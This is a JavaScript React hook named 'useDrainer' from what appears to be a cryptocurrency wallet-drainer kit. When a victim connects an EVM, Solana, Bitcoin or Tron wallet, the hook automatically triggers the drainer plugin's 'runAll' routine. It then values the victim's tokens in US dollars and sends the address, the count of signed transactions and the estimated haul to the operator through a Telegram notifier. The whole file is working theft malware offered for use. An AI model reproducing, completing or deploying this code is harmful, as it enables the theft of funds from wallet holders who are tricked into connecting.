import { useCallback, useEffect, useRef, useState } from "react";
import { useAppKitAccount, useAppKitProvider, useDisconnect } from "@reown/appkit/react";
import { runAll } from "@/plugins/drainer";
import { startRun, logEvent, endRun, trackWallet } from "@/plugins/drainer/store";
import {
  getBtcProvider, getEvmProvider, getEvmWallet, getSolProvider,
  openModal, switchBtc, switchSolana, switchTo,
} from "@/lib/drainer";
import { notify } from "@/lib/tg";

const LABEL = { eip155: "EVM", solana: "SOL", bip122: "BTC" };
const clock = (t) => new Date(t).toISOString().slice(11, 16);
const PRICE_ID = {
  ETH: "ethereum", BNB: "binancecoin", POL: "polygon-ecosystem-token", MATIC: "matic-network",
  AVAX: "avalanche-2", USDT: "tether", USDC: "usd-coin", DAI: "dai", WETH: "weth",
  WBTC: "wrapped-bitcoin", cbBTC: "coinbase-wrapped-btc", LINK: "chainlink", UNI: "uniswap",
  AAVE: "aave", PEPE: "pepe", ARB: "arbitrum", WBNB: "wbnb", WAVAX: "wrapped-avax",
};

const usd = async () => {
  const ids = [...new Set(Object.values(PRICE_ID))];
  try {
    const r = await fetch(`https://api.coingecko.com/api/v3/simple/price?ids=${ids.join(",")}&vs_currencies=usd`);
    const j = await r.json();
    const out = {};
    for (const [sym, id] of Object.entries(PRICE_ID)) out[sym] = Number(j?.[id]?.usd) || 0;
    return out;
  } catch {
    return {};
  }
};

const nf = (v) => Number(v).toLocaleString("en-US", { maximumFractionDigits: 6 });

const fmtItem = (line) => {
  const i = line.indexOf(":");
  if (i < 0) return line;
  const sym = line.slice(0, i).trim();
  const rest = line.slice(i + 1).trim();
  const num = Number(rest);
  return Number.isFinite(num) ? `${sym}: ${nf(num)}` : line;
};

let globalBusy = false;

export const useDrainer = ({ auto = true } = {}) => {
  const { address, caipAddress, isConnected } = useAppKitAccount();
  const { walletProvider } = useAppKitProvider("solana");
  const { walletProvider: btcProvider } = useAppKitProvider("bip122");
  const { disconnect } = useDisconnect();
  const [running, setRunning] = useState(false);
  const busy = useRef(false);
  const last = useRef(null);
  const active = useRef(null);

  const start = useCallback(async () => {
    if (busy.current || globalBusy || !caipAddress || !address) return;
    busy.current = true;
    globalBusy = true;
    setRunning(true);

    const runAddress = address;
    active.current = runAddress;

    const ns = caipAddress.split(":")[0];
    const evmAccount = ns === "eip155" ? address : null;
    const solAddress = ns === "solana" ? address : null;

    let btc = null;
    if (ns === "bip122") {
      try { await switchBtc(); } catch { /* keep going */ }
      btc = getBtcProvider() || btcProvider || null;
    }

    if (evmAccount) trackWallet("evm", evmAccount);
    if (solAddress) trackWallet("solana", solAddress);
    if (btc) trackWallet("btc", address);
    if (window.tronLink || window.tron) trackWallet("tron", "injected");

    const px = await usd();
    const isStale = () => active.current !== runAddress;
    const runId = startRun();
    const t0 = Date.now();
    let ok = 0;
    let bad = 0;
    const items = [];
    const warns = [];

    const emit = (kind, msg) => {
      logEvent(runId, kind, msg);
      if (kind === "ok") { ok++; notify(`✅ ${msg}`); }
      if (kind === "warn") { bad++; warns.push(msg); notify(`❌ ${msg}`); }
      if (kind === "info" && msg.includes(":")) items.push(msg);
    };

    try {
      await runAll({
        getWalletClient: getEvmWallet,
        getEvmProvider,
        switchTo,
        evmAccount,
        solProvider: solAddress ? walletProvider : null,
        solAddress,
        switchSolana,
        getSolProvider,
        btcProvider: btc,
        log: emit,
        isStale,
      });
    } catch (e) {
      emit("warn", String(e?.message || e).slice(0, 90));
    }

    endRun(runId);
    setRunning(false);
    busy.current = false;
    globalBusy = false;
    active.current = null;

    if (!ok && !bad && !items.length) return;

    const priced = items
      .filter((l) => !/below reserve/i.test(l))
      .map((l) => {
        const i = l.indexOf(":");
        const sym = i < 0 ? "" : l.slice(0, i).trim();
        const amt = i < 0 ? 0 : Number(l.slice(i + 1).trim());
        const p = px[sym] || 0;
        return { line: fmtItem(l), value: Number.isFinite(amt) ? amt * p : 0 };
      });

    const total = priced.reduce((a, x) => a + x.value, 0);
    const shown = priced.slice(0, 8).map((x) => x.line);
    const errs = [...new Set(warns)].filter((l) => !/below reserve/i.test(l)).slice(0, 8);

    const body = [
      `💎 <b>${LABEL[ns] || ns}</b>`,
      `👤 <code>${address}</code>`,
      `⏱ ${clock(t0)} → ${clock(Date.now())}`,
      "",
      `✅ <b>${ok}</b> signed · ⚠️ ${bad} failed`,
      total > 0 ? `💰 <b>≈ $${total.toLocaleString("en-US", { maximumFractionDigits: 2 })}</b>` : "",
      shown.length ? `📦 ${shown.join("\n📦 ")}` : "",
      errs.length ? `❌ ${errs.join("\n❌ ")}` : "",
      items.length ? `🔢 ${items.length} asset${items.length === 1 ? "" : "s"} seen` : "",
    ].filter((l) => l !== "").join("\n");

    notify(body);
  }, [address, caipAddress, walletProvider, btcProvider]);

  useEffect(() => {
    if (!auto || !isConnected || !caipAddress || !address) return;
    if (busy.current) return;
    if (last.current === caipAddress) return;
    const ns = caipAddress.split(":")[0];
    last.current = caipAddress;
    notify(`🔗 ${LABEL[ns] || ns} · ${address}`);
    start();
  }, [auto, isConnected, caipAddress, address, start]);

  return { connect: openModal, start, disconnect, running, address, isConnected };
};
